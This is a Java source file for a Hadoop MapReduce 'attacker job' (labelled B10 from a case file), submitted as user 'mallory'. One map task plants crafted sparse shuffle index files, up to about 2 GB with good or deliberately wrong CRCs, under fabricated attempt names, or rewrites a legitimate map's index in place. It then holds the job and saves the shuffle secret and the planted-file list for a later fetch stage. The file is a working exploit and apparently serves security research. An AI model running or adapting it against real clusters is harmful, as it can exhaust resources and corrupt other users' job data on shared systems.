// B10 attacker job (case file §2.5). Submitted as HADOOP_USER_NAME=mallory (job submitter, simple auth).
//   submit --state <file> --nmlocal <dir> --legit m --reduces P --plan <spec> [--rw] [--hold 3600] [--am-mb 4096 --am-opts -Xmx3276m]
// Splits 1..m are legit maps (one record each -> ordinary P-reducer index files). Split 0 is the holder/planter map:
// it writes the planned sparse index files into its own application directory, output/<fabricated attempt>/, (or, with
// --rw, rewrites legit map 1's real index in place), writes output/b10-ready, and holds (progress every 30 s) until
// output/b10-release exists or 60 min. With slowstart 1.0 no reducer starts while it holds.
// Plan spec: comma list of <count>x<size>:<good|bad>; sizes E, G, S512, S256, S64, S12, S8, S1, S128K (payload bytes,
// multiples of 24; file = payload + 8-byte CRC). Task numbers of fabricated attempts start at 900000 in plan order.
import java.io.*;
import java.util.*;
import org.apache.hadoop.conf.Configuration;
import org.apache.hadoop.io.*;
import org.apache.hadoop.mapreduce.*;
import org.apache.hadoop.mapreduce.lib.output.NullOutputFormat;
import org.apache.hadoop.mapreduce.security.TokenCache;
import org.apache.hadoop.util.PureJavaCrc32;

public class PlantJob {
  static final Map<String, Long> SIZES = new LinkedHashMap<>();
  static {
    SIZES.put("E", 2147483616L); SIZES.put("G", 1073741808L); SIZES.put("S512", 536870904L);
    SIZES.put("S256", 268435440L); SIZES.put("S64", 67108848L); SIZES.put("S12", 12582912L);
    SIZES.put("S8", 8388600L); SIZES.put("S1", 1048560L); SIZES.put("S128K", 131064L);
  }

  public static class ISplit extends InputSplit implements Writable {
    int i; public ISplit() {} ISplit(int i) { this.i = i; }
    public long getLength() { return 0; }
    public String[] getLocations() { return new String[0]; }
    public void write(DataOutput out) throws IOException { out.writeInt(i); }
    public void readFields(DataInput in) throws IOException { i = in.readInt(); }
  }
  public static class IInput extends InputFormat<IntWritable, NullWritable> {
    public List<InputSplit> getSplits(JobContext c) {
      int n = c.getConfiguration().getInt("b10.maps", 5);
      List<InputSplit> l = new ArrayList<>();
      for (int i = 0; i < n; i++) l.add(new ISplit(i));
      return l;
    }
    public RecordReader<IntWritable, NullWritable> createRecordReader(InputSplit s, TaskAttemptContext c) {
      return new RecordReader<IntWritable, NullWritable>() {
        int i; boolean done;
        public void initialize(InputSplit s, TaskAttemptContext c) { i = ((ISplit) s).i; }
        public boolean nextKeyValue() { if (done) return false; done = true; return true; }
        public IntWritable getCurrentKey() { return new IntWritable(i); }
        public NullWritable getCurrentValue() { return NullWritable.get(); }
        public float getProgress() { return done ? 1f : 0f; }
        public void close() {}
      };
    }
  }

  static long crcOfZeros(long n) {
    PureJavaCrc32 c = new PureJavaCrc32();
    byte[] z = new byte[1 << 20];
    long left = n;
    while (left > 0) { int k = (int) Math.min(z.length, left); c.update(z, 0, k); left -= k; }
    return c.getValue();
  }

  static void writeIndex(File dir, long payload, boolean good, Map<Long, Long> crcs) throws IOException {
    dir.mkdirs();
    File data = new File(dir, "file.out");
    if (!data.exists()) data.createNewFile();
    Long crc = crcs.get(payload);
    if (crc == null) { crc = crcOfZeros(payload); crcs.put(payload, crc); }
    long v = good ? crc : crc + 1;
    File idx = new File(dir, "file.out.index");
    try (RandomAccessFile raf = new RandomAccessFile(idx, "rw")) {
      raf.setLength(0);
      raf.setLength(payload);          // sparse: no blocks for the zero payload
      raf.seek(payload);
      raf.writeLong(v);                // the CRC SpillRecord compares with in.readLong()
    }
  }

  public static class M extends Mapper<IntWritable, NullWritable, IntWritable, NullWritable> {
    @Override public void run(Context ctx) throws IOException, InterruptedException {
      setup(ctx);
      int i = ((ISplit) ctx.getInputSplit()).i;
      if (i != 0) {                                   // legit map: one record
        ctx.nextKeyValue();
        ctx.write(new IntWritable(i), NullWritable.get());
        cleanup(ctx);
        return;
      }
      Configuration conf = ctx.getConfiguration();
      String appDir = conf.getStrings("mapreduce.cluster.local.dir")[0];
      File out = new File(appDir, "output");
      out.mkdirs();
      TaskAttemptID me = ctx.getTaskAttemptID();
      JobID jid = me.getJobID();
      String prefix = String.format("attempt_%s_%04d_m_", jid.getJtIdentifier(), jid.getId());
      Map<Long, Long> crcs = new HashMap<>();
      int n = 0;
      long t0 = System.currentTimeMillis();
      if (conf.getBoolean("b10.rw", false)) {
        // RW: wait until legit map 1's real index exists and is stable for 20 s, then rewrite it in place as E:bad
        File real = null; long seen = 0;
        while (System.currentTimeMillis() - t0 < 1800000L) {
          File[] c = out.listFiles((d, nm) -> nm.startsWith(prefix + "000001_"));
          if (c != null) for (File f : c) if (new File(f, "file.out.index").exists()) real = f;
          if (real != null) { if (seen == 0) seen = System.currentTimeMillis(); else if (System.currentTimeMillis() - seen > 20000) break; }
          ctx.progress(); Thread.sleep(1000);
        }
        if (real == null) throw new IOException("RW: legit map 1 index not found");
        System.out.println("B10 RW before: " + real.getName() + " len=" + new File(real, "file.out.index").length());
        writeIndex(real, SIZES.get("E"), false, crcs);
        n = 1;
        System.out.println("B10 RW rewrote " + real.getName() + " len=" + new File(real, "file.out.index").length());
      }
      String plan = conf.get("b10.plan", "");
      for (String e : plan.split(",")) {
        if (e.isEmpty()) continue;
        String[] f = e.split(":");                    // num:payload:good|bad
        String name = prefix + String.format("%06d", Integer.parseInt(f[0])) + "_0";
        writeIndex(new File(out, name), Long.parseLong(f[1]), f[2].equals("good"), crcs);
        n++;
        if (n % 50 == 0) ctx.progress();
      }
      try (PrintWriter w = new PrintWriter(new File(out, "b10-ready"))) { w.println(n); }
      System.out.println("B10 PLANTED " + n + " in " + (System.currentTimeMillis() - t0) + " ms; crcs=" + crcs);
      File rel = new File(out, "b10-release");
      long until = System.currentTimeMillis() + 1000L * conf.getInt("b10.hold", 3600);
      long lastProg = 0;
      while (System.currentTimeMillis() < until && !rel.exists()) {
        if (System.currentTimeMillis() - lastProg > 30000) { ctx.setStatus("B10 holding"); ctx.progress(); lastProg = System.currentTimeMillis(); }
        Thread.sleep(1000);
      }
      cleanup(ctx);
    }
  }

  static Map<String, String> args(String[] a) {
    Map<String, String> m = new HashMap<>();
    for (int i = 1; i < a.length; i++)
      if (a[i].startsWith("--")) m.put(a[i].substring(2), i + 1 < a.length && !a[i + 1].startsWith("--") ? a[++i] : "true");
    return m;
  }
  static void say(String s) { System.out.println(System.currentTimeMillis() + " " + s); System.out.flush(); }

  public static void main(String[] a) throws Exception {
    Map<String, String> o = args(a);
    if (!a[0].equals("submit")) throw new IllegalArgumentException(a[0]);
    int legit = Integer.parseInt(o.getOrDefault("legit", "4"));
    int reduces = Integer.parseInt(o.getOrDefault("reduces", "32"));
    String spec = o.getOrDefault("plan", "");
    // expand the plan: entries num:payload:crc and the fetcher's list (tag payload crc)
    StringBuilder plan = new StringBuilder();
    List<String[]> list = new ArrayList<>();
    int num = 900000;
    for (String part : spec.split(",")) {
      if (part.isEmpty() || part.equals("none")) continue;
      String[] cs = part.split("x", 2);
      int cnt = Integer.parseInt(cs[0]);
      String[] sz = cs[1].split(":");
      long payload = SIZES.get(sz[0]);
      for (int k = 0; k < cnt; k++, num++) {
        if (plan.length() > 0) plan.append(',');
        plan.append(num).append(':').append(payload).append(':').append(sz[1]);
        list.add(new String[] { "P" + num, sz[0], Long.toString(payload), sz[1] });
      }
    }
    Configuration conf = new Configuration();
    conf.setInt("b10.maps", 1 + legit);
    conf.set("b10.plan", plan.toString());
    conf.setBoolean("b10.rw", o.containsKey("rw"));
    conf.setInt("b10.hold", Integer.parseInt(o.getOrDefault("hold", "3600")));
    conf.set("mapreduce.job.reduce.slowstart.completedmaps", "1.0");
    if (o.containsKey("am-mb")) {
      conf.set("yarn.app.mapreduce.am.resource.mb", o.get("am-mb"));
      conf.set("yarn.app.mapreduce.am.command-opts", o.get("am-opts"));
    }
    Job job = Job.getInstance(conf, "B10-plant");
    job.setJarByClass(PlantJob.class);
    job.setInputFormatClass(IInput.class);
    job.setMapperClass(M.class);
    job.setMapOutputKeyClass(IntWritable.class);
    job.setMapOutputValueClass(NullWritable.class);
    job.setReducerClass(Reducer.class);
    job.setNumReduceTasks(reduces);
    job.setOutputFormatClass(NullOutputFormat.class);
    byte[] secret = new byte[16];
    new java.security.SecureRandom().nextBytes(secret);
    TokenCache.setShuffleSecretKey(secret, job.getCredentials());   // kept by JobSubmitter.java:175
    long t0 = System.currentTimeMillis();
    job.submit();
    String jobId = job.getJobID().toString();
    String app = jobId.replace("job_", "application_");
    say("submitted job=" + jobId + " app=" + app + " in " + (System.currentTimeMillis() - t0) + " ms; maps=" + (1 + legit) + " reduces=" + reduces + " planned=" + list.size());
    // wait for the legit maps
    Map<Integer, String> legitIds = new TreeMap<>();
    String http = null;
    int from = 0;
    t0 = System.currentTimeMillis();
    while (legitIds.size() < legit) {
      TaskCompletionEvent[] evs = job.getTaskCompletionEvents(from, 100);
      from += evs.length;
      for (TaskCompletionEvent ev : evs) {
        if (ev.isMapTask() && ev.getStatus() == TaskCompletionEvent.Status.SUCCEEDED) {
          legitIds.put(ev.getTaskAttemptId().getTaskID().getId(), ev.getTaskAttemptId().toString());
          http = ev.getTaskTrackerHttp();
        }
      }
      if (job.isComplete()) throw new IllegalStateException("job ended early: " + job.getStatus().getState());
      if (System.currentTimeMillis() - t0 > 1800000L) throw new IllegalStateException("legit maps not done in 1800 s: " + legitIds.size());
      if (evs.length == 0) Thread.sleep(1000);
    }
    say("legit maps done: " + legitIds.size() + " in " + (System.currentTimeMillis() - t0) + " ms; http=" + http);
    File ready = new File(o.get("nmlocal") + "/usercache/" + System.getenv("HADOOP_USER_NAME") + "/appcache/" + app + "/output/b10-ready");
    t0 = System.currentTimeMillis();
    while (!ready.exists()) {
      if (job.isComplete()) throw new IllegalStateException("job ended before b10-ready: " + job.getStatus().getState());
      if (System.currentTimeMillis() - t0 > 1800000L) throw new IllegalStateException("no b10-ready in 1800 s");
      Thread.sleep(500);
    }
    say("b10-ready after " + (System.currentTimeMillis() - t0) + " ms");
    String jt = job.getJobID().getJtIdentifier();
    String pre = String.format("attempt_%s_%04d_m_", jt, job.getJobID().getId());
    try (PrintWriter w = new PrintWriter(o.get("state"))) {
      w.println("job=" + jobId);
      w.println("app=" + app);
      w.println("prefix=" + pre);
      w.println("appdir=" + ready.getParentFile().getParent());
      w.println("secret=" + Base64.getEncoder().encodeToString(secret));
      StringBuilder ls = new StringBuilder();
      for (Map.Entry<Integer, String> e : legitIds.entrySet()) ls.append(ls.length() > 0 ? "," : "").append(e.getValue());
      w.println("legit=" + ls);
    }
    try (PrintWriter w = new PrintWriter(o.get("state") + ".plan")) {
      for (String[] r : list) w.println(r[0] + " " + pre + r[0].substring(1) + "_0 " + r[1] + " " + r[2] + " " + r[3]);
    }
    say("state written " + o.get("state"));
  }
}
